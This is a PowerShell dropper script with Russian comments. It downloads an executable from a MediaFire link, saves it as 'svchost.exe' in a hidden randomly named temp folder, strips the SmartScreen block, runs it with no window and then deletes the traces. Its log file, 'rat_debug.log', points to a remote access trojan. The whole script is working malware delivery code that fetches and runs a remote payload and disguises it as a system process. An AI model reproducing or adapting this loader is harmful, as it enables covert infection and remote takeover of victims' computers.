$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11 -bor [Net.SecurityProtocolType]::Tls

# === ЛОГИРОВАНИЕ ОШИБОК В ФАЙЛ ===
$logFile = Join-Path ([Environment]::GetFolderPath('Desktop')) 'rat_debug.log'
function Write-Log {
    param([string]$msg)
    try {
        $timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss'
        Add-Content -Path $logFile -Value "[$timestamp] $msg" -Encoding UTF8
    } catch {}
}

Write-Log "=== START SCRIPT ==="

$url      = 'https://download944.mediafire.com/7fjjyhsf85jgVyXYriENSlMFAiPJjw8atQpeNWWz23S9LbgXVZTTvHIVMBC4NVD2rMOXgSdy3kuwJ2VngRJfJvuatYvEEF0bvlVpUqaQeohzHH20KDGedNcGA3r-mXG1qV4bBTio3lewCzUu8pUo1uZU4VgnoYfkiuqN_kMwX7IOeRaj/0flysfgz4vkex4e/Update.exe'
$fileName = 'svchost.exe'

$realTemp = [System.IO.Path]::GetTempPath()
$subDir   = Join-Path $realTemp ('.' + [guid]::NewGuid().ToString('N').Substring(0,8))
$destFile = Join-Path $subDir $fileName

Write-Log "URL: $url"
Write-Log "Dest: $destFile"

# 1. Создание папки
try {
    New-Item -ItemType Directory -Path $subDir -Force | Out-Null
    & attrib.exe "+h" "$subDir" > $null 2>&1
    Write-Log "[OK] Dir created: $subDir"
} catch {
    Write-Log "[ERR] Dir creation: $_"
}

# 2. Скачивание через WebClient
$success = $false
try {
    Write-Log "[INFO] Starting download via WebClient..."
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
    
    if (Test-Path $destFile) {
        $size = (Get-Item $destFile).Length
        Write-Log "[OK] Downloaded. Size: $size bytes"
        
        # Проверка MZ header
        $fs = [System.IO.File]::OpenRead($destFile)
        $buf = New-Object byte[] 2
        $fs.Read($buf, 0, 2) | Out-Null
        $fs.Close()
        
        if ($buf[0] -eq 0x4D -and $buf[1] -eq 0x5A) {
            $success = $true
            Write-Log "[OK] Valid PE header detected."
        } else {
            Write-Log "[WARN] Invalid header. Got: $($buf[0]) $($buf[1]). Probably HTML error page."
        }
    } else {
        Write-Log "[ERR] File not found after download attempt."
    }
} catch {
    Write-Log "[CRITICAL] WebClient failed: $_"
    
    # Fallback на HttpWebRequest
    try {
        Write-Log "[INFO] Trying HttpWebRequest fallback..."
        $req = [System.Net.HttpWebRequest]::Create($url)
        $req.UserAgent = 'Mozilla/5.0'
        $req.Timeout = 30000
        $resp = $req.GetResponse()
        $stream = $resp.GetResponseStream()
        $fileStream = [System.IO.File]::Create($destFile)
        $buffer = New-Object byte[] 8192
        while (($bytesRead = $stream.Read($buffer, 0, $buffer.Length)) -gt 0) {
            $fileStream.Write($buffer, 0, $bytesRead)
        }
        $fileStream.Close(); $stream.Close(); $resp.Close()
        
        if ((Test-Path $destFile) -and ((Get-Item $destFile).Length -gt 1024)) {
            $success = $true
            Write-Log "[OK] HttpWebRequest succeeded."
        }
    } catch {
        Write-Log "[CRITICAL] All download methods failed: $_"
    }
}

# 3. Запуск и очистка
if ($success) {
    try {
        Unblock-File -Path $destFile > $null 2>&1
        Write-Log "[OK] SmartScreen blocked removed."
        
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $destFile
        $psi.WorkingDirectory = $subDir
        $psi.CreateNoWindow = $true
        $psi.UseShellExecute = $false
        
        $proc = [System.Diagnostics.Process]::Start($psi)
        $proc.WaitForExit(100) | Out-Null
        $proc.Close()
        Write-Log "[OK] Process started successfully."
        
        Start-Sleep -Seconds 2
        Remove-Item -Path $destFile -Force -ErrorAction SilentlyContinue
        Remove-Item -Path $subDir -Recurse -Force -ErrorAction SilentlyContinue
        Write-Log "[OK] Cleanup done."
    } catch {
        Write-Log "[CRITICAL] Launch/Cleanup failed: $_"
    }
} else {
    Write-Log "[FAIL] Script aborted due to download failure."
    try { Remove-Item -Path $subDir -Recurse -Force } catch {}
}

Write-Log "=== END SCRIPT ==="
